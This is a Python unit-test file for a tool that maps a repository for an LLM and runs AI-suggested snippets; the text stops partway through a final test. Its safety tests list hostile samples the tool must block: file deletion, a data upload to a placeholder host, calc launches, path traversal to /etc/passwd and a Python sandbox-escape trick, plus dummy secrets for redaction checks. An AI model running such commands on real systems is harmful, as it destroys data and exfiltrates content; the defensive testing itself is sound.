"""Run with:  python test_repo_cycle.py   (no pytest or tkinter needed)."""
import json
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

import repo_cycle as r


def snip(text, known=False):
    return r.looks_like_snippet(text, r.extract_blocks(text), known)


class Scout(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.repo = Path(self.tmp.name)
        (self.repo / "app.py").write_text(
            "def alpha():\n"
            "    return 1\n\n"
            "class Worker:\n"
            "    def run_task(self):\n"
            "        return alpha()\n",
            encoding="utf-8",
        )
        (self.repo / "settings.json").write_text('{"mode": "fast"}\n', encoding="utf-8")
        self.addCleanup(self.tmp.cleanup)

    def test_targets_fetch_exact_lines_symbols_and_block_traversal(self):
        targets = [
            {"file": "app.py", "symbol": "Worker.run_task", "start": 0, "end": 0, "reason": "task runner"},
            {"file": "settings.json", "symbol": "", "start": 0, "end": 0, "reason": "config"},
            {"file": "../../etc/passwd", "symbol": "", "start": 1, "end": 5, "reason": "bad path"},
        ]
        repo_map, ctx, count = r.build_ctx_map_and_dump(self.repo, keywords=["alpha"], targets=targets)
        self.assertIn("app.py", repo_map)
        self.assertGreaterEqual(count, 2)
        self.assertIn("===== NECESSARY CODE LIST =====", ctx)
        self.assertIn("6:         return alpha()", ctx)
        self.assertIn('1: {"mode": "fast"}', ctx)
        self.assertIn("[not found] ../../etc/passwd", ctx)
        self.assertTrue((self.repo / "inspect_ctx.txt").is_file())
        # Target line 6 should not be emitted a second time by the keyword pass.
        self.assertEqual(ctx.count("6:         return alpha()"), 1)

    def test_js_css_html_symbol_indexing(self):
        fe = self.repo / "frontend" / "js"
        fe.mkdir(parents=True)
        (fe / "viewport3d.js").write_text(
            "// === WALL INTERSECTIONS ===\n"
            "export function snapWallIntersection(w1, w2) {\n"
            "    const fake = 'function ignored() { }';\n"
            "    const rx = /\\{foo\\}/;\n"
            "    if (w1 === w2) {\n"
            "        return true;\n"
            "    }\n"
            "    return false;\n"
            "}\n\n"
            "const handleWallDrag = (\n"
            "    wall,\n"
            "    pos\n"
            ") => {\n"
            "    return `${pos.x}`;\n"
            "};\n\n"
            "class Viewport3D {\n"
            "    onPointerUp(e) {\n"
            "        return e;\n"
            "    }\n"
            "}\n",
            encoding="utf-8",
        )
        (fe / "style.css").write_text(".wall-panel {\n  color: red;\n}\n", encoding="utf-8")
        (fe / "index.html").write_text('<div id="viewport">\n</div>\n', encoding="utf-8")

        repo_map, fidx = r.scan_repo(self.repo)
        self.assertIn("L1: [WALL INTERSECTIONS]", repo_map)
        self.assertIn("L2-9: snapWallIntersection", repo_map)
        self.assertIn("L11-16: handleWallDrag", repo_map)
        self.assertIn("L19-21: Viewport3D.onPointerUp", repo_map)
        self.assertIn("L1-3: .wall-panel", repo_map)
        self.assertIn("L1: <div id=viewport>", repo_map)
        self.assertNotIn("ignored", repo_map)

        js_entry = fidx["frontend/js/viewport3d.js"]
        sym_dict = {name: span for name, span in js_entry["symbols"]}
        self.assertEqual(sym_dict["snapWallIntersection"], (2, 9))
        self.assertEqual(sym_dict["handleWallDrag"], (11, 16))
        self.assertEqual(sym_dict["Viewport3D.onPointerUp"], (19, 21))

    def test_two_pass_scout_context_curates_and_avoids_keyword_bloat(self):
        fe = self.repo / "frontend" / "js"
        fe.mkdir(parents=True)
        (fe / "viewport3d.js").write_text(
            "function initScene() {\n    return 1;\n}\n\n"
            "function snapWallIntersection(a, b) {\n    // flush wall snap\n    return a;\n}\n\n"
            "function onPointerUp(ev) {\n    // check wall intersect on drop\n    return ev;\n}\n",
            encoding="utf-8",
        )
        # Noisy CSS file mentioning "wall" that should NOT be dumped when curated targets exist
        (fe / "theme.css").write_text("/* wall color */\n.wall { border: 1px solid #ccc; }\n", encoding="utf-8")
        (self.repo / "layout.py").write_text(
            "def place_bathroom_fixtures(room):\n    return room\n",
            encoding="utf-8",
        )

        calls = []

        def mock_llm(_sys_p, user_p, **_kw):
            calls.append(user_p)
            if len(calls) == 1:
                return json.dumps({
                    "goals": [
                        {
                            "symptom": "wall intersections not flush",
                            "mechanism": "wall snap intersection",
                            "queries": ["snapWallIntersection", "flush", "wall"],
                            "file_hints": ["viewport3d.js"],
                        },
                        {
                            "symptom": "objects intersecting walls on drop",
                            "mechanism": "pointerup drop check",
                            "queries": ["onPointerUp", "intersect"],
                            "file_hints": ["viewport3d.js"],
                        },
                        {
                            "symptom": "bathroom positioning awkward",
                            "mechanism": "bathroom fixture layout",
                            "queries": ["place_bathroom_fixtures", "bathroom"],
                            "file_hints": ["layout.py"],
                        },
                    ],
                    "extra_queries": [],
                }), "mock-2b"
            return json.dumps({
                "reasoning": "Wall snap & drop live in viewport3d.js; bathroom layout in layout.py; ignored theme.css.",
                "coverage": [
                    {"goal": "wall intersections", "covered_by": "viewport3d.js:snapWallIntersection"},
                    {"goal": "drop collision", "covered_by": "viewport3d.js:onPointerUp"},
                    {"goal": "bathroom", "covered_by": "layout.py:place_bathroom_fixtures"},
                ],
                "targets": [
                    {"file": "frontend/js/viewport3d.js", "symbol": "snapWallIntersection", "start": 0, "end": 0, "reason": "wall flush"},
                    {"file": "frontend/js/viewport3d.js", "symbol": "onPointerUp", "start": 0, "end": 0, "reason": "drop check"},
                    {"file": "layout.py", "symbol": "place_bathroom_fixtures", "start": 0, "end": 0, "reason": "bathroom"},
                ],
                "fallback_keywords": ["wall"],
            }), "mock-2b"

        orig = r.call_local_llm
        r.call_local_llm = mock_llm
        try:
            res = r.scout_context("wall intersections not flush, drop check, bathroom awkward", self.repo)
        finally:
            r.call_local_llm = orig

        self.assertEqual(len(calls), 2)
        self.assertIn("Top matching locations", calls[1])
        self.assertIn("snapWallIntersection", calls[1])
        self.assertEqual(res["keywords"], [])  # curated targets found -> no noisy keyword dump
        ctx = res["ctx_text"]
        self.assertIn("===== SCOUT REASONING =====", ctx)
        self.assertIn("ignored theme.css", ctx)
        self.assertIn("### frontend\\js\\viewport3d.js L5-8" if r.IS_WIN else "viewport3d.js L5-8", ctx)
        self.assertIn("place_bathroom_fixtures", ctx)
        self.assertNotIn("border: 1px solid #ccc", ctx)  # noisy CSS excluded from FETCHED CODE

    def test_ignores_non_needed_extensions_and_expands_small_helpers(self):
        assets = self.repo / "assets"
        assets.mkdir()
        (assets / "logo.png").write_bytes(b"\x89PNG\r\n")
        (self.repo / ".gitignore").write_text("*.pyc\n", encoding="utf-8")
        (self.repo / "bundle.min.js").write_text("function x(){}\n", encoding="utf-8")
        (self.repo / "ui.py").write_text(
            "def work_area():\n"
            "    return (0, 0, 1920, 1040)\n\n"
            "def show_toast(msg):\n"
            "    bounds = work_area()\n"
            "    return bounds, msg\n",
            encoding="utf-8",
        )
        repo_map, fidx = r.scan_repo(self.repo)
        self.assertNotIn("logo.png", repo_map)
        self.assertNotIn(".gitignore", repo_map)
        self.assertNotIn("bundle.min.js", repo_map)
        self.assertNotIn("[assets]", repo_map)

        expanded = r._finalize_curated_targets(
            [{"file": "ui.py", "symbol": "show_toast", "start": 0, "end": 0, "reason": "toast"}],
            fidx,
            {},
        )
        syms = [t["symbol"] for t in expanded]
        self.assertIn("show_toast", syms)
        self.assertIn("work_area", syms)
    def test_two_pass_scout_context_fallback_when_llm_offline(self):
        (self.repo / "wall_snap.js").write_text(
            "function snapWallToCorner(wall) {\n    return wall;\n}\n",
            encoding="utf-8",
        )
        orig = r.call_local_llm

        def boom(*_a, **_kw):
            raise RuntimeError("offline")

        r.call_local_llm = boom
        try:
            res = r.scout_context("snapWallToCorner wall", self.repo)
        finally:
            r.call_local_llm = orig

        self.assertEqual(res["model_used"], "fallback")
        self.assertTrue(any("wall_snap.js" in t["file"] for t in res["targets"]))
        self.assertIn("snapWallToCorner", res["ctx_text"])

    def test_scout_plan_parses_json_without_executing_anything(self):
        orig = r.call_local_llm
        r.call_local_llm = lambda *a, **kw: (
            '{"targets":[{"file":"app.py","symbol":"alpha","start":0,"end":0,"reason":"helper"}],'
            '"keywords":["Worker"]}',
            "mock-model",
        )
        try:
            targets, kws, model_id = r.scout_plan("fix alpha", "[.]\n  app.py (6L)")
        finally:
            r.call_local_llm = orig
        self.assertEqual(model_id, "mock-model")
        self.assertEqual(len(targets), 1)
        self.assertEqual(targets[0]["symbol"], "alpha")
        self.assertEqual(kws, ["Worker"])

    def test_scout_plan_fallback_on_llm_error(self):
        orig = r.call_local_llm
        def boom(*_a, **_kw):
            raise RuntimeError("offline")
        r.call_local_llm = boom
        try:
            targets, kws, model_id = r.scout_plan("update settings.json", "[.]\n  settings.json (1L)")
        finally:
            r.call_local_llm = orig
        self.assertEqual(model_id, "fallback")
        self.assertTrue(any(t["file"] == "settings.json" for t in targets))
        self.assertTrue(kws)

    def test_compose_scout_prompt_allow_dirty_tree(self):
        orig_flag = r.CFG.get("allow_dirty_tree")
        try:
            r.CFG["allow_dirty_tree"] = False
            p_clean = r.compose_scout_prompt("fix bug", "CTX")
            self.assertNotIn("git status --porcelain", p_clean)

            p_override = r.compose_scout_prompt("fix bug", "CTX", allow_dirty=True)
            self.assertIn("OVERRIDE: Allow dirty git tree is ENABLED", p_override)
            self.assertIn("git status --porcelain", p_override)

            r.CFG["allow_dirty_tree"] = True
            p_cfg = r.compose_scout_prompt("fix bug", "CTX")
            self.assertIn("OVERRIDE: Allow dirty git tree is ENABLED", p_cfg)
        finally:
            r.CFG["allow_dirty_tree"] = orig_flag

    def test_ui_checkbox_config_roundtrip(self):
        orig_cfg_path = r.CONFIG_PATH
        orig_cfg = dict(r.CFG)
        try:
            cfg_file = self.repo / "config.json"
            cfg_file.write_text('{"repo_dir": ""}', encoding="utf-8")
            r.CONFIG_PATH = cfg_file

            # Missing keys fall back to the documented defaults.
            loaded = r.load_config()
            self.assertTrue(loaded["watch_copy"])
            self.assertTrue(loaded["include_header"])

            # UI toggles persist and are re-read from disk.
            for key in ("watch_copy", "include_header", "auto_run_inspects", "allow_dirty_tree", "confirm_dangerous"):
                self.assertFalse(r.set_config_bool(key, False))
                self.assertFalse(r.load_config()[key])
                self.assertTrue(r.set_config_bool(key, True))
                self.assertTrue(r.load_config()[key])

            # Manual config edits sometimes use string/number booleans.
            r.CFG["confirm_dangerous"] = "false"
            self.assertFalse(r.cfg_bool("confirm_dangerous", True))
            r.CFG["confirm_dangerous"] = "1"
            self.assertTrue(r.cfg_bool("confirm_dangerous", False))
        finally:
            r.CONFIG_PATH = orig_cfg_path
            r.CFG.clear()
            r.CFG.update(orig_cfg)


class FenceParsing(unittest.TestCase):
    def test_plain_fence(self):
        b = r.extract_blocks("Intro\n```python\nprint(1)\n```\nOutro")
        self.assertEqual(b, [{"lang": "python", "code": "print(1)"}])

    def test_weird_language_tags(self):
        self.assertEqual(r.extract_blocks("```c++\nint x;\n```")[0]["lang"], "c++")
        b = r.extract_blocks('```python title="a.py"\nprint(1)\n```')
        self.assertEqual(b, [{"lang": "python", "code": "print(1)"}])
        self.assertEqual(r.extract_blocks("```{.python}\nx=1\n```")[0]["lang"], "python")

    def test_nested_fence_inside_here_string(self):
        t = "```powershell\n$s = @'\n```python\nx=1\n```\n'@\n```"
        b = r.extract_blocks(t)
        self.assertEqual(len(b), 1)
        self.assertIn("```python", b[0]["code"])
        self.assertTrue(b[0]["code"].endswith("'@"))

    def test_four_backtick_outer(self):
        t = "````md\n```python\nx=1\n```\n````"
        b = r.extract_blocks(t)
        self.assertEqual(len(b), 1)
        self.assertIn("```python", b[0]["code"])

    def test_tilde_fence_and_multiple_blocks(self):
        b = r.extract_blocks("~~~ps1\nls\n~~~\ntext\n```py\nx=1\n```")
        self.assertEqual([x["lang"] for x in b], ["ps1", "py"])

    def test_indentation_and_crlf_preserved(self):
        self.assertEqual(r.extract_blocks("  x = 1\n  y = 2")[0]["code"], "  x = 1\n  y = 2")
        b = r.extract_blocks("```python\r\na = 1\r\nb = 2\r\n```\r\n")
        self.assertEqual(b[0]["code"], "a = 1\r\nb = 2")

    def test_stray_closing_fence(self):
        b = r.extract_blocks("git status\n```\n\nSome prose after")
        self.assertEqual(b[0]["code"], "git status")

    def test_bare_fence_after_prose_is_an_opener(self):
        b = r.extract_blocks("Run this:\n```\ngit status\n```")
        self.assertEqual(b[0]["code"], "git status")

    def test_unclosed_fence(self):
        self.assertEqual(r.extract_blocks("```python\nprint(1)")[0]["code"], "print(1)")

    def test_inline_triple_backticks_are_not_fences(self):
        self.assertFalse(r.has_fence("use ```code``` inline"))


class Detection(unittest.TestCase):
    PROSE = [
        "Write a function that parses the config file.",
        "Directory structure looks fine to me, thanks.",
        "Category: bugs\nStatus (open) - see notes; priority = high",
        "# Summary of changes\nWe fixed the parser.",
        "Please open utils.py and check it.",
        "Import statements should be sorted.",
        "pipeline is slow today",
        "make sure to commit first",
    ]

    def test_prose_is_ignored_from_any_source(self):
        for t in self.PROSE:
            self.assertFalse(snip(t, known=False), t)

    def test_commands_detected_anywhere(self):
        for t in ["git status", "python tests/run_all.py", "Get-ChildItem | Select-Object Name",
                  "$code = @'\nx\n'@", "import os, sys", "from pathlib import Path",
                  "```\nls\n```", "python -m scripts.repo_map"]:
            self.assertTrue(snip(t), t)

    def test_unfenced_multiline_code_needs_known_source(self):
        code = "x = compute(a, b)\nif x:\n    print(x)\nresult = {'a': x}"
        self.assertFalse(snip(code, known=False))
        self.assertTrue(snip(code, known=True))

    def test_known_source_still_rejects_prose(self):
        self.assertFalse(snip("This is a long answer.\nIt has several sentences.\nNone of them is code.", known=True))

    def test_own_output_never_retriggers(self):
        self.assertFalse(snip("Exit code: 0\nfine"))
        self.assertFalse(snip("x\n\n--- git status --short ---\n M a.py"))

    def test_whitespace_only(self):
        for t in ["", " ", "   \n", "\n\n\t"]:
            self.assertFalse(snip(t))


class Routing(unittest.TestCase):
    def runner(self, text):
        b = r.extract_blocks(text)
        return r.detect_runner(b[0]["lang"], b[0]["code"])

    def test_unfenced_python_patch_goes_to_python(self):
        self.assertEqual(self.runner("import re\ntxt = open('a.py').read()\nassert txt.count('x') == 1\n"), "python")

    def test_tag_wins_over_first_word(self):
        self.assertEqual(self.runner("```python\ndir = 'x'\nprint(dir)\n```"), "python")
        self.assertEqual(self.runner("```py\nprint(1)\n```"), "python")
        self.assertEqual(self.runner("```python3\nprint(1)\n```"), "python")

    def test_ps_wrapper_with_embedded_python_stays_powershell(self):
        t = "$code = @'\nimport re\nimport os\ndef f():\n    return 1\nassert f()\n'@\nSet-Content __run.py $code"
        self.assertEqual(self.runner(t), "powershell")
        self.assertEqual(self.runner("```python\n" + t + "\n```"), "powershell")  # mis-tagged

    def test_fast_classify_kinds(self):
        fc = lambda t: r.fast_classify(r.extract_blocks(t))
        self.assertEqual(fc("```powershell\npython -m scripts.repo_map\n```")["kind"], "repo_map")
        self.assertEqual(fc("```powershell\nGet-Content a | Out-File inspect_ctx.txt\n```")["kind"], "inspect")
        self.assertEqual(fc("```powershell\npython tests/run_all.py\n```")["kind"], "patch")
        self.assertEqual(fc("```python\nprint(1)\n```")["runner"], "python")
        self.assertIsNone(fc("```\nsome ambiguous words here\n```"))
        self.assertIsNone(fc("```powershell\na\n```\n```python\nb\n```"))  # multi-block -> LLM

    def test_normalize_plan_survives_garbage(self):
        blocks = r.extract_blocks("```python\nprint(1)\n```")
        p = r.normalize_plan({"kind": "banana", "block_index": "x", "risk": None}, blocks)
        self.assertEqual((p["kind"], p["block_index"], p["risk"], p["runner"]), ("other", 0, "medium", "python"))
        p = r.normalize_plan({"kind": "repo_map", "block_index": 99}, blocks)  # LLM claims repo_map falsely
        self.assertEqual((p["kind"], p["block_index"]), ("other", 0))

    def test_ps_header_skipped_for_param_and_using(self):
        self.assertTrue(r._needs_bare_start("# c\nparam([string]$x)\n$x"))
        self.assertTrue(r._needs_bare_start("using namespace System.IO\nls"))
        self.assertFalse(r._needs_bare_start("Get-ChildItem"))


class Danger(unittest.TestCase):
    def test_labels(self):
        self.assertIn("file deletion", r.find_dangers("Remove-Item foo"))
        self.assertIn("git discard/force", r.find_dangers("git reset --hard HEAD~1"))
        self.assertIn("git discard/force", r.find_dangers("git push origin main --force"))
        self.assertIn("network access", r.find_dangers("curl http://x"))
        self.assertIn("dynamic code execution", r.find_dangers("iex $s"))
        self.assertEqual(r.find_dangers("python tests/run_all.py"), [])
        self.assertEqual(r.find_dangers("del x\nprint(1)"), [])  # python `del` statement is fine

    def test_confirmation_gate_honors_setting(self):
        self.assertTrue(r.needs_danger_confirmation(["file deletion"], True))
        self.assertFalse(r.needs_danger_confirmation(["file deletion"], False))
        self.assertFalse(r.needs_danger_confirmation([], True))


class Runner(unittest.TestCase):
    def setUp(self):
        self.repo = Path(tempfile.mkdtemp())
        (self.repo / "helper.py").write_text("X = 42\n", encoding="utf-8")
        r.CFG["python_exe"] = sys.executable
        r.REPO_DIR = self.repo

    def test_runs_python_verbatim_and_imports_repo_modules(self):
        rc, out, _ = r.run_snippet("import helper\nprint(helper.X)\nprint('Привет فارسی')", "python", self.repo, 20)
        self.assertEqual(rc, 0)
        self.assertIn("42", out)
        self.assertIn("فارسی", out)

    def test_no_temp_files_left_in_repo(self):
        r.run_snippet("print(1)", "python", self.repo, 20)
        self.assertEqual(sorted(p.name for p in self.repo.iterdir()), ["helper.py"])

    def test_nonzero_exit_and_stderr(self):
        rc, out, _ = r.run_snippet("import sys\nprint('o')\nsys.stderr.write('e')\nsys.exit(3)", "python", self.repo, 20)
        self.assertEqual(rc, 3)
        self.assertIn("[stderr]", out)

    def test_transient_artifacts_are_git_excluded(self):
        if not shutil.which("git"):
            self.skipTest("git not available")
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp)
            subprocess.run(["git", "init", "-q"], cwd=repo, check=True, capture_output=True)
            (repo / "__run.py").write_text("print(1)\n", encoding="utf-8")
            r.ensure_git_excludes(repo)
            status = subprocess.run(
                ["git", "status", "--porcelain"], cwd=repo, capture_output=True, text=True, encoding="utf-8",
            ).stdout
            self.assertNotIn("__run.py", status)

    def test_allow_dirty_hides_untracked_from_child_git_status(self):
        if not shutil.which("git"):
            self.skipTest("git not available")
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp)
            subprocess.run(["git", "init", "-q"], cwd=repo, check=True, capture_output=True)
            (repo / "dirty.txt").write_text("x\n", encoding="utf-8")
            guard = (
                "import subprocess\n"
                "if subprocess.check_output(['git', 'status', '--porcelain'], text=True).strip():\n"
                "    raise SystemExit('ABORT: working tree is not clean')\n"
                "print('OK')\n"
            )
            rc, out, _ = r.run_snippet(guard, "python", repo, 20, allow_dirty=False)
            self.assertEqual(rc, 1, out)
            self.assertIn("ABORT", out)
            rc, out, _ = r.run_snippet(guard, "python", repo, 20, allow_dirty=True)
            self.assertEqual(rc, 0, out)
            self.assertIn("OK", out)

    def test_stdin_is_closed_so_input_cannot_hang(self):
        rc, out, _ = r.run_snippet("input('x')", "python", self.repo, 20)
        self.assertNotEqual(rc, 0)
        self.assertIn("EOFError", out)

    def test_timeout_kills_process(self):
        t0 = __import__("time").time()
        rc, out, _ = r.run_snippet("import time\ntime.sleep(60)", "python", self.repo, 1)
        self.assertLess(__import__("time").time() - t0, 15)
        self.assertNotEqual(rc, 0)
        self.assertIn("timed out", out)

    def test_clip_output(self):
        s = "a" * 1000
        self.assertEqual(r.clip_output(s, 0), s)
        c = r.clip_output(s, 100)
        self.assertIn("truncated 900", c)
        self.assertLess(len(c), 200)


class Enhancements(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.repo = Path(self.tmp.name)
        r.CFG["python_exe"] = sys.executable
        r.REPO_DIR = self.repo
        self.addCleanup(self.tmp.cleanup)

    def test_extract_traceback_context_py_js_and_blocks_traversal(self):
        fe = self.repo / "frontend" / "js"
        fe.mkdir(parents=True)
        (fe / "viewport3d.js").write_text("\n".join(f"// line {i}" for i in range(1, 41)), encoding="utf-8")
        (self.repo / "worker.py").write_text("\n".join(f"x_{i} = {i}" for i in range(1, 30)), encoding="utf-8")

        tb = (
            'Traceback (most recent call last):\n'
            f'  File "{self.repo / "worker.py"}", line 15, in run\n'
            '  File "/etc/passwd", line 2, in bad\n'
            'TypeError at http://127.0.0.1:8000/js/viewport3d.js:25:10\n'
        )
        ctx = r.extract_traceback_context(tb, self.repo, radius=3)
        self.assertIn("### worker.py L12-18", ctx)
        self.assertIn("15: x_15 = 15", ctx)
        self.assertIn("### frontend/js/viewport3d.js L22-28", ctx)
        self.assertIn("25: // line 25", ctx)
        self.assertNotIn("passwd", ctx)

        # compose_reply attaches crash context only when rc != 0
        reply_ok, _ = r.compose_reply("other", 0, tb, 0.0, 60000)
        reply_fail, note_fail = r.compose_reply("other", 1, tb, 0.0, 60000)
        self.assertNotIn("--- crash site context ---", reply_ok)
        self.assertIn("--- crash site context ---", reply_fail)
        self.assertIn("crash lines", note_fail)

    def test_detect_test_command_across_ecosystems(self):
        orig_cmd = r.CFG.get("test_cmd", "")
        try:
            r.CFG["test_cmd"] = ""
            self.assertIsNone(r.detect_test_command(self.repo))

            (self.repo / "Cargo.toml").write_text("[package]\nname='x'\n", encoding="utf-8")
            self.assertEqual(r.detect_test_command(self.repo), ("cargo test", "powershell", "cargo test"))
            (self.repo / "Cargo.toml").unlink()

            (self.repo / "package.json").write_text('{"scripts":{"test":"jest"}}', encoding="utf-8")
            self.assertEqual(r.detect_test_command(self.repo), ("npm test", "powershell", "npm test"))
            (self.repo / "package.json").unlink()

            (self.repo / "pytest.ini").write_text("[pytest]\n", encoding="utf-8")
            self.assertEqual(r.detect_test_command(self.repo)[1:], ("python", "pytest"))

            (self.repo / "tests").mkdir()
            (self.repo / "tests" / "run_all.py").write_text("print('ok')\n", encoding="utf-8")
            self.assertEqual(r.detect_test_command(self.repo)[1:], ("python", "tests/run_all.py"))

            r.CFG["test_cmd"] = "pytest -q"
            self.assertEqual(r.detect_test_command(self.repo), ("pytest -q", "powershell", "pytest -q"))
        finally:
            r.CFG["test_cmd"] = orig_cmd

    def test_run_snippet_streams_live_output(self):
        chunks = []
        code = "import sys\nprint('line1', flush=True)\nsys.stderr.write('err1\\n')\n"
        rc, out, _ = r.run_snippet(code, "python", self.repo, 20, on_output=chunks.append)
        self.assertEqual(rc, 0)
        joined = "".join(chunks)
        self.assertIn("line1", joined)
        self.assertIn("[stderr] err1", joined)
        self.assertIn("line1", out)
        self.assertIn("[stderr]", out)

    def test_should_auto_run_inspect(self):
        orig_flag = r.CFG.get("auto_run_inspects", True)
        orig_hints = r.CFG.get("source_title_hints", ["AI Studio"])
        try:
            r.CFG["auto_run_inspects"] = True
            r.CFG["source_title_hints"] = ["AI Studio"]
            inspect_ps = {"kind": "inspect", "runner": "powershell", "risk": "low"}
            inspect_py = {"kind": "inspect", "runner": "python", "risk": "low"}
            repo_map_ps = {"kind": "repo_map", "runner": "powershell", "risk": "low"}
            patch_ps = {"kind": "patch", "runner": "powershell", "risk": "medium"}

            valid_ps_ctx = (
                "$code = @'\n"
                "from pathlib import Path\n"
                "txt = Path('app.py').read_text(encoding='utf-8').splitlines()\n"
                "out = '\\n'.join(f'{i}: {ln}' for i, ln in enumerate(txt, 1))\n"
                "Path('inspect_ctx.txt').write_text(out, encoding='utf-8')\n"
                "'@; [IO.File]::WriteAllText(\"$PWD\\__ctx.py\", $code, (New-Object Text.UTF8Encoding $false)); "
                "python __ctx.py; if ($LASTEXITCODE -eq 0) { Get-Content inspect_ctx.txt -Raw -Encoding UTF8 | Set-Clipboard; Remove-Item __ctx.py }"
            )
            valid_py_ctx = (
                "from pathlib import Path\n"
                "lines = Path('app.py').read_text(encoding='utf-8').splitlines()\n"
                "Path('inspect_ctx.txt').write_text('\\n'.join(lines), encoding='utf-8')\n"
            )
            valid_repo_map = "python -m scripts.repo_map"

            self.assertTrue(r.should_auto_run_inspect(inspect_ps, valid_ps_ctx, True, True, self.repo))
            self.assertTrue(r.should_auto_run_inspect(inspect_py, valid_py_ctx, True, True, self.repo))
            self.assertTrue(r.should_auto_run_inspect(repo_map_ps, valid_repo_map, True, True, self.repo))

            # Context / flag / source gates
            self.assertFalse(r.should_auto_run_inspect(inspect_ps, valid_ps_ctx, False, True, self.repo))
            self.assertFalse(r.should_auto_run_inspect(inspect_ps, valid_ps_ctx, True, False, self.repo))
            self.assertFalse(r.should_auto_run_inspect(patch_ps, valid_ps_ctx, True, True, self.repo))
            r.CFG["source_title_hints"] = []
            self.assertFalse(r.should_auto_run_inspect(inspect_ps, valid_ps_ctx, True, True, self.repo))
            r.CFG["source_title_hints"] = ["AI Studio"]

            # All 11 audit bypass vectors (each mentioning inspect_ctx.txt) MUST be blocked
            attacks_ps = [
                "# inspect_ctx.txt\nMove-Item a.py b.py",
                "# inspect_ctx.txt\n[IO.File]::Delete('a.py')",
                "# inspect_ctx.txt\nStart-Process calc.exe",
                "# inspect_ctx.txt\ngit checkout .",
                "# inspect_ctx.txt\nSet-Content app.py 'hacked'",
                "# inspect_ctx.txt\ndel app.py",
                "# inspect_ctx.txt\n(New-Object Net.WebClient).UploadString('http://x', 'd')",
                "# inspect_ctx.txt\nRemove-Item -Recurse src",
                "python __ctx.py; # inspect_ctx.txt",  # pre-existing unknown __ctx.py
                valid_ps_ctx + "; Start-Process calc",  # trailing injection
            ]
            for atk in attacks_ps:
                self.assertFalse(r.should_auto_run_inspect(inspect_ps, atk, True, True, self.repo), atk)

            attacks_py = [
                "# inspect_ctx.txt\nimport subprocess\nsubprocess.run(['calc'])",
                "# inspect_ctx.txt\nimport os\nos.system('calc')",
                "# inspect_ctx.txt\nopen('app.py', 'w').write('x')",
                "# inspect_ctx.txt\nfrom pathlib import Path\nPath('app.py').write_text('x')",
                "# inspect_ctx.txt\ngetattr(__import__('os'), 'system')('calc')",
                "# inspect_ctx.txt\n().__class__.__mro__[1].__subclasses__()",
            ]
            for atk in attacks_py:
                self.assertFalse(r.should_auto_run_inspect(inspect_py, atk, True, True, self.repo), atk)

            self.assertFalse(r.should_auto_run_inspect(repo_map_ps, "python -m scripts.repo_map; Remove-Item a", True, True, self.repo))

            r.CFG["auto_run_inspects"] = False
            self.assertFalse(r.should_auto_run_inspect(inspect_ps, valid_ps_ctx, True, True, self.repo))
        finally:
            r.CFG["auto_run_inspects"] = orig_flag
            r.CFG["source_title_hints"] = orig_hints

    def test_secret_files_skipped_and_values_redacted(self):
        (self.repo / "secrets.json").write_text('{"api_key": "sk-1234567890abcdef123456"}', encoding="utf-8")
        (self.repo / "credentials.yaml").write_text("password: mySecretPassword99\n", encoding="utf-8")
        (self.repo / ".env.local").write_text("API_KEY=AIzaSyDummySecretValue1234567890\n", encoding="utf-8")
        (self.repo / "server.pem").write_text("-----BEGIN PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----\n", encoding="utf-8")
        (self.repo / "id_rsa").write_text("ssh-rsa AAAA", encoding="utf-8")
        (self.repo / "app_cfg.json").write_text(
            '{\n  "mode": "fast",\n  "api_key": "super_secret_value_123",\n  "password": "hunter2_password"\n}\n',
            encoding="utf-8",
        )
        (self.repo / "code.py").write_text(
            "def parse(info):\n    token = info.strip()\n    return token\n",
            encoding="utf-8",
        )

        repo_map, ctx, _ = r.build_ctx_map_and_dump(
            self.repo,
            keywords=["api_key", "password", "token"],
            targets=[{"file": "secrets.json", "symbol": "", "start": 0, "end": 0, "reason": "explicit"}],
        )
        for hidden in ("secrets.json", "credentials.yaml", ".env.local", "server.pem", "id_rsa"):
            self.assertNotIn(hidden, repo_map)
        self.assertNotIn("sk-1234567890abcdef123456", ctx)
        self.assertNotIn("mySecretPassword99", ctx)
        self.assertNotIn("AIzaSyDummySecretValue", ctx)
        self.assertNotIn("super_secret_value_123", ctx)
        self.assertNotIn("hunter2_password", ctx)
        self.assertIn("[REDACTED]", ctx)
        # Normal Python expressions must not be redacted
        self.assertIn("token = info.strip()", ctx)

    def test_config_write_aborts_on_invalid_json(self):
        orig_cfg_path = r.CONFIG_PATH
        orig_cfg = dict(r.CFG)
        orig_repo = r.REPO_DIR
        try:
            bad_cfg = self.repo / "config.json"
            bad_raw = '{\n  "model": "minicpm5-2b",\n}\n'  # trailing comma
            bad_cfg.write_text(bad_raw, encoding="utf-8")
            r.CONFIG_PATH = bad_cfg

            with self.assertRaises(ValueError):
                r.set_config_bool("auto_run_inspects", False)
            with self.assertRaises(ValueError):
                r.set_repo_dir(str(self.repo))
            # Broken file must remain completely intact (never overwritten with {})
            self.assertEqual(bad_cfg.read_text(encoding="utf-8"), bad_raw)
        finally:
            r.CONFIG_PATH = orig_cfg_path
            r.CFG.clear()
            r.CFG.update(orig_cfg)
            r.REPO_DIR = orig_repo

    def test_empty_repo_dir_and_empty_source_title_hints(self):
        orig_cfg_path = r.CONFIG_PATH
        orig_cfg = dict(r.CFG)
        orig_repo = r.REPO_DIR
        try:
            cfg_file = self.repo / "config.json"
            cfg_file.write_text('{"repo_dir": ""}', encoding="utf-8")
            r.CONFIG_PATH = cfg_file
            r.init_config()
            self.assertFalse(r.REPO_DIR.is_dir())
            with self.assertRaises(ValueError):
                r.set_repo_dir("")

            self.assertFalse(r.is_known_source_title("AI Studio - Google Chrome", []))
            self.assertFalse(r.is_known_source_title("Windows PowerShell", ["AI Studio"]))
            self.assertTrue(r.is_known_source_title("AI Studio - Google Chrome", ["AI Studio"]))
        finally:
            r.CONFIG_PATH = orig_cfg_path
            r.CFG.clear()
            r.CFG.update(orig_cfg)
            r.REPO_DIR = orig_repo

    def test_utf8_bom_python_symbols_and_no_optional_locks(self):
        (self.repo / "bom_mod.py").write_bytes(
            b"\xef\xbb\xbfdef bom_ok():\n    return 7\n"
        )
        repo_map, ctx, _ = r.build_ctx_map_and_dump(
            self.repo,
            targets=[{"file": "bom_mod.py", "symbol": "bom_ok", "start": 0, "end": 0, "reason": "bom"}],
        )
